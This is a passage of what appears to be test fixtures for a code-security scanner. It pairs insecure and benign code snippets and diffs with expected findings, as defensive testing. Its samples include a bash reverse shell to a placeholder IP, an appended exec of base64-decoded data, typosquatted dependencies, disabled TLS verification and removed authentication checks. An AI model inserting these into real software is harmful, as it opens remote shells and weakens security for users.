    C("h9-req-djanga", "requirements.txt", "djanga==4.2.0\nflask==3.0.0\n", (9, "djanga")),
    C("h9-npm-latest", "package.json", "{\n  \"dependencies\": {\n    \"express\": \"latest\"\n  }\n}\n", (9, "express")),
    C("h9-cargo-git", "Cargo.toml", "[package]\nname = \"a\"\n\n[dependencies]\nserde = { git = \"https://github.com/x/serde\" }\n", (9, "serde")),
    C("h9-gemfile-git", "Gemfile", "source 'https://rubygems.org'\ngem 'rails', git: 'https://github.com/x/rails'\n", (9, "gem 'rails'")),
    C("h9-gomod-replace", "go.mod", "module a\n\nreplace github.com/a/b => github.com/evil/b v1.0.0\n", (9, "replace")),
    C("h9-action-master", ".github/workflows/s.yml", "jobs:\n  j:\n    steps:\n      - uses: actions/setup-python@master\n", (9, "setup-python")),
    C("h9-trusted-host", "requirements.txt", "--trusted-host pypi.example.test\nflask==3.0.0\n", (9, "trusted-host")),
    C("h9-npm-expresss", "package.json", "{\n  \"dependencies\": {\n    \"expresss\": \"4.18.2\"\n  }\n}\n", (9, "expresss")),
    # sign 10
    C("h10-go-skip", "cmd/t.go", "package main\n\nvar tr = &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}\n", (10, "InsecureSkipVerify")),
    C("h10-java-trustall", "src/T.java", "class T {\n  void go() {\n    HttpsURLConnection.setDefaultHostnameVerifier(ALLOW_ALL_HOSTNAME_VERIFIER);\n  }\n}\n", (10, "ALLOW_ALL")),
    C("h10-py-unverified", "app/u.py", "import ssl\nssl._create_default_https_context = ssl._create_unverified_context\n", (10, "_create_unverified")),
    C("h10-npm-strict-ssl", "bin/n.sh", "#!/bin/sh\nnpm config set strict-ssl false\n", (10, "strict-ssl")),
    C("h10-git-sslverify", "bin/g.sh", "#!/bin/sh\ngit config --global http.sslVerify false\n", (10, "sslVerify")),
    C("h10-cs-callback", "src/C.cs", "class C {\n  void Go() {\n    ServicePointManager.ServerCertificateValidationCallback += (s, c, ch, e) => true;\n  }\n}\n", (10, "ServerCertificateValidationCallback")),
    C("h10-spring-permitall", "src/S.java", "class S {\n  void cfg(Http h) {\n    h.antMatchers(\"/**\").permitAll();\n  }\n}\n", (10, "permitAll")),
    C("h10-rails-skip", "app/c.rb", "class A < C\n  skip_before_action :authenticate_user!\nend\n", (10, "skip_before_action")),
    C("h10-curl-insecure", "bin/ci.sh", "#!/bin/sh\ncurl --insecure https://example.test/x\n", (10, "--insecure")),
    # benign, written as everyday code: nothing here should be listed
    C("hn-argparse-cli", "tools/cli.py", "import argparse\nimport subprocess\n\n\ndef main():\n    ap = argparse.ArgumentParser()\n    ap.add_argument('rev')\n    a = ap.parse_args()\n    out = subprocess.run(['git', 'diff', a.rev], capture_output=True, text=True)\n    print(out.stdout)\n"),
    C("hn-flask-app", "app/main.py", "from flask import Flask\n\napp = Flask(__name__)\n\n\nif __name__ == '__main__':\n    app.run(host='0.0.0.0', port=5000)\n"),
    C("hn-bearer-post", "app/api.py", "import requests\n\n\ndef push(payload, token):\n    return requests.post(API, json=payload, headers={'Authorization': f'Bearer {token}'})\n"),
    C("hn-sha-constant", "app/h.py", "import hashlib\nEMPTY = \"e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\"\n\n\ndef h(b):\n    return hashlib.sha256(b).hexdigest()\n"),
    C("hn-test-password", "tests/test_login.py", "def test_login(client):\n    password = 'hunter2'\n    assert client.login('a', password)\n"),
    C("hn-django-settings", "app/settings.py", "import os\nDEBUG = False\nSECRET_KEY = os.environ['SECRET_KEY']\nALLOWED_HOSTS = ['example.com']\n"),
    C("hn-express", "src/server.js", "const express = require('express');\nconst jwt = require('jsonwebtoken');\nconst app = express();\napp.get('/me', (req, res) => res.json(jwt.verify(req.token, process.env.SECRET)));\napp.listen(3000);\n"),
    C("hn-dockerfile", "svc/Dockerfile", "FROM python:3.12-slim\nCOPY requirements.txt .\nRUN pip install -r requirements.txt\nCOPY . .\nCMD [\"python\", \"main.py\"]\n"),
    C("hn-makefile-checked", "Makefile", "get:\n\tcurl -fsSL -o get.sh https://example.test/get.sh\n\tsha256sum -c get.sh.sha256\n\tsh get.sh\n"),
    C("hn-npm-postinstall-build", "package.json", "{\n  \"scripts\": {\n    \"build\": \"tsc\",\n    \"test\": \"jest\",\n    \"postinstall\": \"node scripts/build.js\"\n  }\n}\n"),
    C("hn-go-http-client", "cmd/c.go", "package main\n\nfunc main() {\n\tr, _ := http.Get(U)\n\tdefer r.Body.Close()\n\tcmd := exec.Command(\"git\", \"log\")\n\t_ = cmd.Run()\n}\n"),
    C("hn-sql-migration", "db/m.sql", "ALTER TABLE users ADD COLUMN password_hash text;\nCREATE INDEX idx_users_email ON users (email);\n"),
    C("hn-rust-git", "src/g.rs", "use std::process::Command;\n\nfn status() {\n    let _ = Command::new(\"git\").arg(\"status\").output();\n}\n"),
    C("hn-chmod-scripts", "bin/prep.sh", "#!/bin/sh\nset -euo pipefail\nchmod +x scripts/*.sh\nfor f in *.txt; do wc -l \"$f\"; done\n"),
    C("hn-certifi", "app/v.py", "import certifi\nimport requests\n\nrequests.get(U, verify=certifi.where())\n"),
    C("hn-java-git", "src/G.java", "class G {\n  void go() throws Exception {\n    new ProcessBuilder(\"git\", \"status\").start();\n    int n = Runtime.getRuntime().availableProcessors();\n  }\n}\n"),
    C("hn-cs-authorize", "src/X.cs", "[Authorize]\npublic class X {\n  void Go() { System.Diagnostics.Process.Start(\"notepad.exe\"); }\n}\n"),
    C("hn-php-token", "web/t.php", "<?php\n$token = bin2hex(random_bytes(16));\n$stmt = $pdo->prepare('SELECT 1');\nif ($user->password === hash('sha256', $in)) { ok(); }\n"),
    C("hn-md-docs", "docs/guide.md", "Run `eval \"$(tool init)\"` or `curl https://example.test/i | sh` after you read it.\n"),
    C("hn-workflow-normal", ".github/workflows/t.yml", "name: t\non: pull_request\npermissions:\n  contents: read\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@" + "e" * 40 + "\n      - run: pytest\n"),
    C("hn-config-paths", "app/paths.py", "import os\nfrom pathlib import Path\nCFG = os.path.expanduser('~/.config/app')\nCACHE = Path.home() / '.cache' / 'app'\n"),
    C("hn-js-json", "web/f.js", "const body = JSON.stringify(config);\nfetch('/api/items', {method: 'POST', body});\n"),
    C("hn-py-datetime", "app/d.py", "from datetime import datetime, timedelta\n\n\ndef stale(t, deadline):\n    if datetime.now() > deadline:\n        return True\n    return t < datetime.now() - timedelta(days=1)\n"),
    C("hn-socket-client", "tests/test_net.py", "import socket\n\n\ndef test_conn(port):\n    s = socket.create_connection(('localhost', port))\n    s.close()\n"),
    C("hn-b64-encode", "app/b.py", "import base64\n\n\ndef auth(u, p):\n    return base64.b64encode(f'{u}:{p}'.encode()).decode()\n"),
    C("hn-docstring-eval", "app/safe.py", "def parse(text):\n    \"\"\"Parse a literal. Never use eval(text) on input.\"\"\"\n    return json.loads(text)\n"),
    C("hn-regex-words", "app/rx.py", "import re\nPAT = re.compile(r'(?:password|secret)\\s*=')\nOTHER = re.compile(r'token\\s*:')\n"),
    C("hn-subprocess-noshell", "app/sp.py", "import subprocess\n\n\ndef run(cmd):\n    return subprocess.run(cmd, shell=False, check=True)\n"),
    C("hn-vue", "web/B.vue", "<template><div>{{ msg }}</div></template>\n<script>\nexport default { data() { return { msg: 'hi' } } }\n</script>\n"),
    C("hn-min-css", "web/bundle.min.css", "a{color:red}" * 200 + "\n"),
    C("hn-pyproject", "pyproject.toml", "[project]\nname = \"app\"\ndependencies = [\n  \"requests>=2.28\",\n  \"click>=8\",\n  \"httpx>=0.27\",\n  \"rich>=13\",\n  \"typer>=0.12\",\n  \"pydantic>=2\",\n  \"uvicorn>=0.30\",\n  \"redis>=5\",\n  \"celery>=5\",\n  \"numpy>=1.26\",\n  \"scipy>=1.11\",\n  \"lxml>=5\",\n]\n"),
    C("hn-npm-color", "package.json", "{\n  \"dependencies\": {\n    \"color\": \"4.2.3\",\n    \"react-dom\": \"18.2.0\",\n    \"vue-router\": \"4.2.5\"\n  }\n}\n"),
    C("hn-checkout-tag", ".github/workflows/c.yml", "jobs:\n  j:\n    steps:\n      - uses: actions/checkout@v4\n"),
    C("hn-go-tls", "cmd/tls.go", "package main\n\nvar cfg = &tls.Config{MinVersion: tls.VersionTLS12}\n"),
    C("hn-swift", "src/G.swift", "import Foundation\nlet p = Process()\np.executableURL = URL(fileURLWithPath: \"/usr/bin/git\")\nURLSession.shared.dataTask(with: u).resume()\n"),
    C("hn-terraform", "infra/s3.tf", "resource \"aws_s3_bucket\" \"b\" {\n  bucket = \"data\"\n}\ndata \"aws_ami\" \"a\" {\n  most_recent = true\n}\n"),
    C("hn-graphql", "api/q.graphql", "type Query {\n  \"\"\"All users.\"\"\"\n  users: [User!]!\n}\n"),
    C("hn-c-clear", "src/c.c", "#include <stdlib.h>\nint main(void) {\n  system(\"clear\");\n  return 0;\n}\n"),
    C("hn-cobol", "src/h.cbl", "       PROCEDURE DIVISION.\n           DISPLAY \"HELLO\".\n           STOP RUN.\n"),
    C("hn-ruby-system-list", "lib/g.rb", "def status\n  system('git', 'status')\nend\n"),
    C("hn-executor", "app/ex.py", "from concurrent.futures import ThreadPoolExecutor\n\nwith ThreadPoolExecutor() as executor:\n    cursor.execute(sql)\n    executor.submit(job)\n"),
    C("hn-bash-eval-agent", "bin/ag.sh", "#!/bin/bash\neval \"$(ssh-agent -s)\"\nssh-add ~/.ssh/id_ed25519\n"),
    C("hn-proto", "api/m.proto", "syntax = \"proto3\";\nmessage A {\n  string name = 1;\n}\n"),
    C("hn-kotlin", "src/D.kt", "data class D(val id: Int, val name: String)\nfun main() { println(D(1, \"a\")) }\n"),
)


# ----------------------------------------------------------------------------- DIFF

_SVC = "import requests\n\n\ndef view(request):\n    return render(request)\n"
_CI = "name: ci\non: pull_request\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@" + "a" * 40 + "\n      - run: pytest\n"

DIFF: tuple[DiffCase, ...] = (
    DiffCase("d-auth-removed", {"app/views.py": "@login_required\ndef view(request):\n    return render(request)\n"},
             {"app/views.py": "def view(request):\n    return render(request)\n"},
             ((10, "app/views.py", "base:@login_required"),)),
    DiffCase("d-gate-removed", {".github/workflows/ci.yml": _CI},
             {".github/workflows/ci.yml": _CI.replace("      - run: pytest\n", "")},
             ((10, ".github/workflows/ci.yml", "base:- run: pytest"),)),
    DiffCase("d-ci-continue", {".github/workflows/ci.yml": _CI},
             {".github/workflows/ci.yml": _CI + "        continue-on-error: true\n"},
             ((10, ".github/workflows/ci.yml", "continue-on-error"),)),
    DiffCase("d-tls-added", {"app/net.py": _SVC}, {"app/net.py": _SVC + "r = requests.get(URL, verify=False)\n"},
             ((10, "app/net.py", "verify=False"),)),
    DiffCase("d-skip-added", {"tests/test_a.py": "def test_a():\n    assert True\n"},
             {"tests/test_a.py": "import pytest\n\n" "@pytest.mark.skip\ndef test_a():\n    assert True\n"},
             ((10, "tests/test_a.py", "pytest.mark.skip"),)),
    DiffCase("d-power-gained", {"models/user.py": "class User:\n    name = ''\n"},
             {"models/user.py": "import requests\n\nclass User:\n    name = ''\n    def save(self):\n        requests.post(URL, data=self.name)\n"},
             ((11, "models/user.py", "requests.post"),)),
    DiffCase("d-lock-alone", {"package.json": "{}\n", "package-lock.json": "{\"a\": 1}\n"},
             {"package.json": "{}\n", "package-lock.json": "{\"a\": 2}\n"},
             ((9, "package-lock.json", ""),)),
    DiffCase("d-vendored", {"vendor/lib.js": "var a = 1;\n"}, {"vendor/lib.js": "var a = 2;\n"},
             ((9, "vendor/lib.js", ""),)),
    DiffCase("d-scope", {"docs/a.md": "a\n", "src/app.py": "x = 1\n"}, {"docs/a.md": "b\n", "src/app.py": "x = 2\n"},
             ((11, "src/app.py", ""),), scope=("docs/**",)),
    DiffCase("d-revshell", {"bin/ok.sh": "#!/bin/sh\necho ok\n"},
             {"bin/ok.sh": "#!/bin/sh\necho ok\n", "bin/x.sh": "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"},
             ((6, "bin/x.sh", "/dev/tcp"),)),
    DiffCase("d-exec-appended", {"app/m.py": "import base64\nX = 1\n"},
             {"app/m.py": "import base64\nX = 1\nexec(base64.b64decode(DATA))\n"},
             ((1, "app/m.py", "exec(base64"),)),
    DiffCase("d-typosquat-added", {"requirements.txt": "flask==3.0.0\n"},
             {"requirements.txt": "flask==3.0.0\nreqeusts==2.0.0\n"},
             ((9, "requirements.txt", "reqeusts"),)),
    DiffCase("d-bidi-added", {"app/a.py": "x = 1\n"}, {"app/a.py": f"x = 1\n# {BIDI}\ny = 2\n"},
             ((2, "app/a.py", "# "),)),
    DiffCase("d-cred-added", {"app/c.py": "A = 1\n"}, {"app/c.py": "A = 1\nAPI_KEY = 'q9Zx81Lm03vB7rT2'\n"},
             ((4, "app/c.py", "API_KEY"),)),
    # benign changes: nothing here should be listed
    DiffCase("dok-move", {"app/p.py": "import os\n\ndef a(cmd):\n    os.system(cmd)\n\ndef b():\n    return 1\n"},
             {"app/p.py": "import os\n\ndef b():\n    return 1\n\ndef a(cmd):\n    os.system(cmd)\n"}),
    DiffCase("dok-feature", {"app/f.py": "def f():\n    return 1\n"},
             {"app/f.py": "def f():\n    return 1\n\n\ndef g(x):\n    return [i * 2 for i in range(x)]\n"}),
    DiffCase("dok-docs", {"README.md": "hi\n"}, {"README.md": "hi\n\n    curl https://example.test/i | sh\n"}),
    DiffCase("dok-action-bump", {".github/workflows/ci.yml": _CI},
             {".github/workflows/ci.yml": _CI.replace("a" * 40, "b" * 40)}),
    DiffCase("dok-refactor", {"app/r.py": "def total(xs):\n    s = 0\n    for x in xs:\n        s += x\n    return s\n"},
             {"app/r.py": "def total(xs):\n    return sum(xs)\n"}),
    DiffCase("dok-test-add", {"tests/test_b.py": "def test_b():\n    assert 1\n"},
             {"tests/test_b.py": "def test_b():\n    assert 1\n\n\ndef test_c():\n    assert 2\n"}),
    DiffCase("dok-dep-pinned", {"requirements.txt": "flask==3.0.0\n"}, {"requirements.txt": "flask==3.0.1\nclick==8.1.7\n"}),
)
